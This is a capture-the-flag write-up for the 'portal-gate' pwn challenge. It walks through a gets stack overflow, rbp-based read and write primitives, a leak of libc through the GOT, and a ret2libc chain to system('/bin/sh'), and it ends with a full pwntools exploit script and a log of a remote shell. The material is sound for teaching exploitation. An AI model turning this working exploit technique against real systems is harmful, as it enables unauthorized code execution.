---
title: portal-gate
date: 2026-11-30
category: pwn
event: N0v4CTF 2026
standfirst: >-
  A tiny non-PIE binary with a gets overflow, but no pop rdi anywhere and no win function. The intended primitive is not a gadget chain: two code blocks take their pointer from rbp, so controlling rbp gives arbitrary gets and printf calls.
summary: N0v4CTF 2026 · gets overflow, no pop rdi, rbp-controlled calls
solver: w6rst
files:
  - vuln
  - libc.so.6
  - ld-linux-x86-64.so.2
checksec:
  relro: Partial
  canary: false
  nx: true
  pie: false
  rpath: none
  runpath: none
  fortify: false
---

## 1. Initial Analysis

<div class="code">
<pre><code>vuln_patched: ELF 64-bit LSB executable, x86-64, dynamically linked,
              interpreter ./ld-linux-x86-64.so.2, not stripped
libc.so.6:    GNU C Library (Ubuntu GLIBC 2.39-0ubuntu8.12)</code></pre>
</div>

The binary ships its own loader and libc, and `RUNPATH` is `.`, so the remote
almost certainly uses those exact files.

## 2. Program Analysis

`main` only sets stdio buffering and calls `portal_gate`:

<div class="code">
<pre><code><span class="k">void</span> portal_gate(<span class="k">void</span>) {
    <span class="k">char</span> local_38[<span class="n">48</span>];                 <span class="c">// rbp-0x30</span>
    puts(<span class="s">"Enter password to open the gate:"</span>);
    gets(local_38);
    printf(<span class="s">"Password '%s' is incorrect!\n"</span>, local_38);
}</code></pre>
</div>

Disassembly of the interesting part:

<div class="code">
<pre><code>4011a2  puts("Enter password to open the gate:")
4011b1  lea rax,[rbp-0x30]
4011b5  mov rdi,rax
4011bd  call gets                    &lt;- unbounded write
4011c2  lea rax,[rbp-0x30]
4011c6  mov rsi,rax
4011c9  lea rax,"Password '%s' is incorrect!\n"
4011d0  mov rdi,rax
4011d8  call printf                  &lt;- arbitrary read of rbp-0x30
4011de  leave
4011df  ret</code></pre>
</div>

Import list is only `puts`, `printf`, `gets`, `setvbuf`. There is no flag
function: the goal is a shell, so `system`/`execve` from the provided libc.

Two facts drive everything:

1. `leave` is `mov rsp,rbp; pop rbp`, so **every** `rbp` you control also
   moves the stack pointer.
2. Both the `gets` block (`0x4011b1`) and the `printf` block (`0x4011c2`)
   compute their argument as `rbp-0x30`.

So a controlled `rbp` is simultaneously a read address, a write address, and
a stack pivot.

Relevant globals:

<div class="code">
<pre><code>0x404000  puts@got        0x404018  setvbuf@got
0x404008  printf@got      0x404030  stdout  (copy relocation)
0x404010  gets@got        0x404040  stdin   (copy relocation)</code></pre>
</div>

## 3. Vulnerability Analysis

`gets(local_38)` writes without a bound into a 48-byte buffer:

<div class="code">
<pre><code>rbp-0x30  buffer
rbp+0x00  saved rbp        -&gt; offset 0x30
rbp+0x08  return address   -&gt; offset 0x38</code></pre>
</div>

No canary, so the saved `rbp` and return address are both attacker data.

The non-obvious primitive is the arbitrary read:

<div class="code">
<pre><code>return to 0x4011c2 with rbp = 0x404048
  -&gt; rsi = 0x404048-0x30 = 0x404018 = setvbuf@got
  -&gt; printf("%s", *(0x404018))  leaks a libc pointer</code></pre>
</div>

and the arbitrary write:

<div class="code">
<pre><code>return to 0x4011b1 with a chosen rbp
  -&gt; rdi = rbp-0x30 -&gt; gets() writes wherever we point it</code></pre>
</div>

The catch is the stack. `leave` sets `rsp = rbp`, so if `rbp = 0x404048`,
then `gets`/`printf` run with their stack inside `.bss`. Two consequences:

* The RELRO segment is page-aligned read-only at `0x403000-0x403fff`. A call
  entered with `rsp = 0x404048` pushes down into that page and dies. Measured
  crash: `SIGSEGV` at `_IO_new_file_underflow` with `rsp = 0x403fa8`.
* The first attempt wrote a pivot frame at `0x404030`; the `gets` NUL
  terminator landed on `0x404040`, which is the `stdin` **copy relocation**.
  Because the executable's copy preempts libc's `stdin`, every later `gets`
  dereferenced a corrupted `FILE*` and crashed. Any staged write must stay at
  or above `0x404048`.

## 4. Exploitation Strategy

1. Use the stack overflow to enter the `gets` block with `rbp = 0x404078`
   (`dest 0x404048`, real stack, because this block is entered straight from
   the original `leave`).
2. That `gets` writes a ladder into `.bss`. The ladder uses `pop rbp; ret`
   (`0x40117d`, an unaligned gadget inside `register_tm_clones`) to change
   `rbp` without moving `rsp`, and `leave; ret` with a high `rbp` to lift
   `rsp` into high `.bss`.
3. The leak block runs with `rbp = 0x404048` and `rsp = 0x404810`: printf
   reads `setvbuf@got` while its own stack stays in the writable page.
4. After the leak, the ladder lifts `rsp` to `0x404c10` and enters the `gets`
   block with `rbp = 0x404e00`, so the final chain is read into `.bss` above
   the stack.
5. That block's `leave` pivots to the chain:
   `ret; pop rdi; ret; "/bin/sh"; system`.

Alignment: the chain is entered at `0x404e08`; after `ret` -> `pop rdi` ->
`system`, `rsp = 0x404e28`, which is `8 mod 16`, so `system` gets a correctly
aligned stack.

## 5. Information Leaks

The leak is `setvbuf@got`, parsed as the six nonzero bytes between the two
literal parts of the format string:

<div class="code">
<pre><code>Password '&lt;6 bytes&gt;' is incorrect!</code></pre>
</div>

<div class="code">
<pre><code>libc.address = u64(raw.ljust(<span class="n">8</span>, b<span class="s">"\x00"</span>)) - libc.sym[<span class="s">"setvbuf"</span>]</code></pre>
</div>

Validating `libc.address & 0xfff == 0` detects a truncated leak (an embedded
zero byte) or a libc mismatch. Against the live service the base was
`0x7f589aa5f000`, confirming the shipped libc:

<div class="code">
<pre><code>setvbuf  0x88550   ret       0x2882f
pop rdi  0x10f78b  system    0x58750
/bin/sh  0x1cb42f</code></pre>
</div>

## 6. Exploit Development

The ladder is one 3 KB `gets` payload. Offsets are relative to
`0x404048`:

<div class="code">
<pre><code>put(<span class="n">0x404048</span>, <span class="n">0x404c00</span>); put(<span class="n">0x404050</span>, leave_ret)  <span class="c"># leak leave -&gt; high rsp</span>
put(<span class="n">0x404078</span>, <span class="n">0x404800</span>); put(<span class="n">0x404080</span>, leave_ret)  <span class="c"># block1 leave -&gt; high rsp</span>
put(<span class="n">0x404800</span>, <span class="n">0x404048</span>); put(<span class="n">0x404808</span>, printf_block)
put(<span class="n">0x404c00</span>, <span class="n">0x404e00</span>); put(<span class="n">0x404c08</span>, gets_block)</code></pre>
</div>

Walk-through:

<div class="code">
<pre><code>0x404078: pop rbp = 0x404800 ; ret = leave_ret
   leave: rsp = 0x404800, pop rbp = 0x404048, ret = printf_block
      leak printf with rbp = 0x404048, rsp = 0x404810
   leave: rsp = 0x404048, pop rbp = 0x404c00, ret = leave_ret
      leave: rsp = 0x404c00, pop rbp = 0x404e00, ret = gets_block
         final gets at 0x404dd0, rsp = 0x404c10
         leave -&gt; chain at 0x404e08</code></pre>
</div>

The final chain must sit above the call stack (`0x404e00+`) so the `gets` and
`printf` frames do not overwrite it.

Three bugs found while developing this:

* Writing the pivot at `0x404030` corrupted the `stdin` copy relocation.
* Stack-pivoting `printf` into low `.bss` smashed it into the read-only
  RELRO page.
* `ROP(libc)` returns already-relocated gadget addresses once
  `libc.address` is set. Adding `libc.address` again produced a non-canonical
  address (`0xffffef90f78b`) and a silent `SIGSEGV`. Use
  `rop.find_gadget([...]).address` directly.

## 7. Final Exploit

<div class="code">
  <div class="code-cap">exploit.py</div>
<pre><code><span class="k">import</span> sys
<span class="k">from</span> pwn <span class="k">import</span> *
<!-- -->
<span class="k">def</span> start(argv=[], *a, **kw):
    <span class="k">if</span> args.GDB:
        <span class="k">return</span> gdb.debug([exe] + argv, gdbscript=gdbscript, *a, **kw)
    <span class="k">elif</span> args.REMOTE:
        <span class="k">return</span> remote(sys.argv[<span class="n">1</span>], int(sys.argv[<span class="n">2</span>]), *a, **kw)
    <span class="k">return</span> process([exe] + argv, *a, **kw)
<!-- -->
gdbscript = <span class="s">'''
init-pwndbg
set follow-fork-mode parent
set follow-exec-mode same
continue
'''</span>.format(**locals())
<!-- -->
exe = <span class="s">'./vuln_patched'</span>
elf = context.binary = ELF(exe, checksec=<span class="k">False</span>)
libc = ELF(<span class="s">'./libc.so.6'</span>, checksec=<span class="k">False</span>)
context.terminal = [<span class="s">'tmux'</span>, <span class="s">'splitw'</span>, <span class="s">'-h'</span>]
context.log_level = <span class="s">'info'</span>
<!-- -->
offset = <span class="n">0x30</span>
gets_block = <span class="n">0x4011b1</span>
printf_block = <span class="n">0x4011c2</span>
leave_ret = <span class="n">0x4011de</span>
stage = <span class="n">0x404048</span>
leak_rbp = <span class="n">0x404048</span>
final_rbp = <span class="n">0x404e00</span>
<!-- -->
<span class="k">def</span> build_stage():
    buf = bytearray(b<span class="s">'\x00'</span> * (<span class="n">0x404c10</span> - stage))
    <span class="k">def</span> put(addr, val):
        o = addr - stage
        buf[o:o + <span class="n">8</span>] = p64(val)
    put(<span class="n">0x404048</span>, <span class="n">0x404c00</span>)
    put(<span class="n">0x404050</span>, leave_ret)
    put(<span class="n">0x404078</span>, <span class="n">0x404800</span>)
    put(<span class="n">0x404080</span>, leave_ret)
    put(<span class="n">0x404800</span>, leak_rbp)
    put(<span class="n">0x404808</span>, printf_block)
    put(<span class="n">0x404c00</span>, final_rbp)
    put(<span class="n">0x404c08</span>, gets_block)
    <span class="k">return</span> bytes(buf)
<!-- -->
<span class="k">def</span> attempt():
    <span class="k">global</span> io
    io = start()
    io.recvuntil(b<span class="s">'gate:\n'</span>)
    p0 = flat(b<span class="s">'A'</span> * offset, stage + <span class="n">0x30</span>, gets_block)
    io.send(p0 + b<span class="s">'\n'</span> + build_stage() + b<span class="s">'\n'</span>)
    <span class="k">for</span> _ <span class="k">in</span> range(<span class="n">2</span>):
        io.recvuntil(b<span class="s">"Password '"</span>)
        io.recvuntil(b<span class="s">"' is incorrect!\n"</span>)
    io.recvuntil(b<span class="s">"Password '"</span>)
    raw = io.recvuntil(b<span class="s">"' is incorrect!\n"</span>, drop=<span class="k">True</span>)
    libc.address = u64(raw.ljust(<span class="n">8</span>, b<span class="s">'\x00'</span>)) - libc.sym[<span class="s">'setvbuf'</span>]
    <span class="k">if</span> libc.address &amp; <span class="n">0xfff</span>:
        io.close()
        <span class="k">return</span> <span class="k">False</span>
    log.success(<span class="s">'libc = %#x'</span> % libc.address)
    rop = ROP(libc)
    chain = flat(
        b<span class="s">'\x00'</span> * offset,
        <span class="n">0</span>,
        rop.find_gadget([<span class="s">'ret'</span>]).address,
        rop.find_gadget([<span class="s">'pop rdi'</span>, <span class="s">'ret'</span>]).address,
        next(libc.search(b<span class="s">'/bin/sh'</span>)),
        libc.sym[<span class="s">'system'</span>],
    )
    <span class="k">if</span> b<span class="s">'\n'</span> <span class="k">in</span> chain:
        io.close()
        <span class="k">return</span> <span class="k">False</span>
    io.send(chain + b<span class="s">'\n'</span>)
    io.recvuntil(b<span class="s">"Password '"</span>)
    io.recvuntil(b<span class="s">"' is incorrect!\n"</span>)
    sleep(<span class="n">0</span>.<span class="n">3</span>)
    io.sendline(b<span class="s">'cat flag.txt; cat /flag.txt; id'</span>)
    <span class="k">print</span>(io.recvrepeat(<span class="n">2</span>).decode(errors=<span class="s">'replace'</span>))
    io.interactive()
    <span class="k">return</span> <span class="k">True</span>
<!-- -->
<span class="k">for</span> _ <span class="k">in</span> range(<span class="n">30</span>):
    <span class="k">try</span>:
        <span class="k">if</span> attempt():
            break
    <span class="k">except</span> EOFError:
        io.close()</code></pre>
</div>

<div class="code">
<pre><code>$ python3 exploit.py 34.87.191.188 9001 REMOTE
[+] libc = 0x7f589aa5f000
NVR{Re72LibC_1s_n0t_s0_E4syyyyy}
uid=1001(ctf) gid=1001(ctf) groups=1001(ctf)</code></pre>
</div>

## 8. Conclusion

The challenge hides its primitive in ordinary-looking code. There is no
`pop rdi`, but `lea rax,[rbp-0x30]` appears twice: once feeding `gets`, once
feeding `printf`. Control `rbp` and you have arbitrary read and write for
free.

The real difficulty is not the ROP chain but the stack. `leave` ties `rsp` to
`rbp`, so every useful pointer is also a stack pivot. Two environment details
decide whether it works:

* `0x403000-0x403fff` is read-only RELRO, so pivoted calls must run high in
  `.bss`.
* `0x404040` is the `stdin` copy relocation; writing there silently breaks
  every later `gets`.

Once the ladder keeps `rsp` at `0x404810` and the leak is parsed, the rest is
a textbook ret2libc with the shipped glibc 2.39.

## Related

- [[Stack Overflow Basics]]
- [[ret2win and ret2libc]]
- [[Libc Identification and Offsets]]
- [[Pwn-Index]]
